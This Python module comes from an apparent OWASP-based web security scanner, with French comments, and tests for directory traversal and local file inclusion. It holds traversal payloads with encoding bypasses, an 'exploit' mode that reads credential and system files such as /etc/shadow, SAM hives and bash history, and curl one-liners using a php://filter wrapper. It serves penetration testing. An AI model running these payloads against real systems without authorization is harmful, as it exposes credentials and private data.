# modules/athz/athz_01.py
"""
WSTG-ATHZ-01: Testing Directory Traversal File Include
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
import asyncio
from typing import List, Dict, Optional
import urllib.parse
import base64

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_ATHZ_01(BaseModule):
    """
    Module de test des traversées de répertoire
    Détecte les vulnérabilités LFI (Local File Inclusion)
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Testing Directory Traversal File Include"
        self.wstg_id = "WSTG-ATHZ-01"
        self.description = "Test for directory traversal and local file inclusion vulnerabilities"

        # Fichiers sensibles par OS
        self.sensitive_files = {
        'linux': [
        '/etc/passwd',
        '/etc/shadow',
        '/etc/hosts',
        '/etc/hostname',
        '/etc/issue',
        '/etc/issue.net',
        '/etc/group',
        '/etc/crontab',
        '/etc/sudoers',
        '/etc/ssh/sshd_config',
        '/root/.bashrc',
        '/root/.bash_history',
        '/var/log/apache2/access.log',
        '/var/log/apache2/error.log',
        '/var/log/nginx/access.log',
        '/var/log/nginx/error.log',
        '/var/log/auth.log',
        '/var/log/syslog',
        '/proc/self/environ',
        '/proc/self/cmdline',
        '/proc/version',
        '/proc/cpuinfo',
        '/proc/meminfo'
        ],
        'windows': [
        'windows\\win.ini',
        'windows\\system32\\drivers\\etc\\hosts',
        'windows\\system32\\config\\SAM',
        'windows\\repair\\SAM',
        'windows\\system32\\config\\system',
        'windows\\system32\\config\\software',
        'boot.ini',
        'autoexec.bat',
        'config.sys',
        'php.ini',
        'web.config'
        ]
        }

        # Signatures de fichiers
        self.file_signatures = {
        'passwd': 'root:x:0:0:',
        'shadow': 'root:$6$',
        'win.ini': '[fonts]',
        'hosts': '127.0.0.1',
        'config': '<?xml',
        'log': 'Apache',
        'environ': 'DOCUMENT_ROOT='
        }

        # Encodages pour contournement
        self.encodings = [
        ('../', '%2e%2e%2f'),
        ('../', '%252e%252e%252f'),
        ('../', '..%2f'),
        ('../', '..\\'),
        ('../', '....//'),
        ('../', '..;/'),
        ('/', '%2f'),
        ('.', '%2e')
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des traversées de répertoire
        """
        self.logger.info(f" Scan Directory Traversal sur {self.target}")

        try:
            # 1. Trouver les paramètres suspects
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} paramètres suspects trouvés")

            # 2. Tester chaque point d'entrée
            for point in entry_points:
                await self._test_directory_traversal(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Lecture de fichiers sensibles
        """
        self.logger.info(f" Exploitation Directory Traversal sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            if vuln.category == 'lfi_vulnerable':
                # Lire des fichiers sensibles
                files_read = await self._read_sensitive_files(vuln)

                if files_read:
                    vuln.confirmed = True
                    vuln.severity = Severity.CRITICAL
                    vuln.cvss = 9.0
                    vuln.extracted_files = files_read
                    vuln.manual_check = self._get_manual_verification(vuln)
                    confirmed.append(vuln)

        return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les paramètres suspects (file, path, document, etc.)
        """
        entry_points = []

        # Mots-clés indicateurs de fichiers
        file_keywords = [
        'file', 'path', 'doc', 'document', 'folder', 'root', 'load',
        'read', 'page', 'include', 'require', 'open', 'dir', 'directory',
        'lang', 'language', 'template', 'style', 'theme', 'view', 'content',
        'menu', 'module', 'controller', 'action', 'func', 'callback',
        'pg', 'php', 'inc', 'conf', 'config', 'setting', 'data'
        ]

        # URLs avec paramètres
        if '?' in self.target:
            base, query = self.target.split('?', 1)
            params = query.split('&')

            for param in params:
                if '=' in param:
                    name, value = param.split('=', 1)
                    if any(keyword in name.lower() for keyword in file_keywords):
                        entry_points.append({
                        'url': base,
                        'method': 'GET',
                        'parameter': name,
                        'original_value': value,
                        'type': 'url'
                        })

        # Crawler pour trouver d'autres paramètres
        try:
            response, status, headers = await asyncio.wait_for(self.http.get(self.target), timeout=5)
            forms = self._extract_forms(response)

            for form in forms:
                for field in form['fields']:
                    field_name = field['name'].lower()
                    if any(keyword in field_name for keyword in file_keywords):
                        entry_points.append({
                        'url': form['action'],
                        'method': form['method'],
                        'parameter': field['name'],
                        'type': 'form',
                        'form_data': form
                        })

        except Exception as e:
            self.logger.debug(f"Erreur crawling: {e}")

        return entry_points

    async def _test_directory_traversal(self, point: Dict):
        """
        Teste un point d'entrée pour les traversées de répertoire
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        # Construire les payloads de test
        test_payloads = [
        '../../../../etc/passwd',
        '..\\..\\..\\windows\\win.ini',
        '....//....//....//etc/passwd',
        '..;/..;/..;/etc/passwd',
        'file:///etc/passwd'
        ]

        # Ajouter les payloads encodés
        for payload in test_payloads[:2]: # Limiter
            for original, encoded in self.encodings:
                encoded_payload = payload.replace(original, encoded)

                try:
                    encoded_param = urllib.parse.quote(encoded_payload)

                    if method.upper() == 'GET':
                        test_url = f"{url}?{param}={encoded_param}"
                        response, status, headers = await asyncio.wait_for(self.http.get(test_url), timeout=5)
                    else:
                        data = {param: encoded_payload}
                        response, status, headers = await asyncio.wait_for(self.http.post(url, data=data), timeout=5)

                    # Analyser la réponse
                    file_detected, file_type = self._is_file_included(response)

                    if file_detected:
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-LFI-{len(self.vulnerabilities)+1}",
                        name="Local File Inclusion (LFI)",
                        description=f"Parameter '{param}' allows file inclusion",
                        severity=Severity.CRITICAL,
                        cvss=8.5,
                        url=url,
                        parameter=param,
                        method=method,
                        payload=encoded_payload[:100],
                        file_type=file_type,
                        evidence=self._extract_evidence(response, file_type),
                        solution="Validate and sanitize file paths, use whitelist",
                        references=[
                        "https://owasp.org/www-community/attacks/Path_Traversal",
                        "https://portswigger.net/web-security/file-path-traversal"
                        ]
                        )
                        self.vulnerabilities.append(vuln)
                        return # Une vulnérabilité suffit

                except Exception as e:
                    continue

    def _is_file_included(self, response: str) -> tuple:
        """
        Vérifie si un fichier a été inclus
        """
        for file_type, signature in self.file_signatures.items():
            if signature in response:
                return True, file_type

        # Vérifier les patterns de base
        if 'root:x:0:0:' in response:
            return True, 'passwd'
        if '[fonts]' in response:
            return True, 'win.ini'
        if 'Microsoft' in response or 'Windows' in response:
            return True, 'windows'
        if '<?php' in response:
            return True, 'php_source'

        return False, None

    def _extract_evidence(self, response: str, file_type: str) -> str:
        """
        Extrait une preuve de l'inclusion
        """
        if file_type == 'passwd':
            # Extraire la première ligne de /etc/passwd
            lines = response.split('\n')
            for line in lines:
                if 'root:' in line:
                    return line.strip()
        elif file_type == 'win.ini':
            lines = response.split('\n')
            for line in lines:
                if '[fonts]' in line:
                    return line.strip()
        else:
            # Retourner les premières lignes
            lines = response.split('\n')
            return '\n'.join(lines[:5])

        return response[:200]

    async def _read_sensitive_files(self, vuln: Vulnerability) -> List[Dict]:
        """
        Tente de lire des fichiers sensibles
        """
        files_read = []
        url = vuln.url
        param = vuln.parameter
        method = vuln.method

        # Déterminer l'OS
        os_type = 'linux' # Par défaut
        files_to_try = self.sensitive_files.get(os_type, [])

        for file_path in files_to_try[:10]: # Limiter
            try:
                # Construire le payload
                if os_type == 'linux':
                    payload = f'../../../../{file_path.lstrip("/")}'
                else:
                    payload = f'..\\..\\..\\{file_path}'

                encoded = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await asyncio.wait_for(self.http.get(test_url), timeout=5)
                else:
                    data = {param: payload}
                    response, status, headers = await asyncio.wait_for(self.http.post(url, data=data), timeout=5)

                # Vérifier si le fichier a été lu
                file_detected, _ = self._is_file_included(response)
                if file_detected:
                    files_read.append({
                    'file': file_path,
                    'content': response[:500]
                    })

            except Exception as e:
                continue

        return files_read

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        import re
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

            forms.append({
            'action': action_match.group(1) if action_match else self.target,
            'method': method_match.group(1).upper() if method_match else 'GET',
            'fields': fields
            })

        return forms

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle - {vuln.name}",
        'steps': [
        f"1. Testez le paramètre {vuln.parameter}:",
        f" {vuln.url}?{vuln.parameter}=../../../../etc/passwd",
        "2. Si 'root:x:0:0:' apparaît, la vulnérabilité est confirmée",
        "3. Testez avec différents encodages:",
        " - %2e%2e%2fetc%2fpasswd",
        " - ..%252f..%252fetc%252fpasswd",
        " - ....//....//....//etc/passwd",
        "4. Pour Windows: ..\\..\\..\\windows\\win.ini",
        "5. Testez les wrappers PHP: php://filter/convert.base64-encode/resource=index.php"
        ],
        'tools': f"""
# Test simple
curl '{vuln.url}?{vuln.parameter}=../../../../etc/passwd'

# Test encodé
curl '{vuln.url}?{vuln.parameter}=%2e%2e%2f%2e%2e%2fetc%2fpasswd'

# Test double encodage
curl '{vuln.url}?{vuln.parameter}=%252e%252e%252fetc%252fpasswd'

# Test Windows
curl '{vuln.url}?{vuln.parameter}=..\\..\\..\\windows\\win.ini'

# Test wrapper PHP
curl '{vuln.url}?{vuln.parameter}=php://filter/convert.base64-encode/resource=index.php'
        """
        }
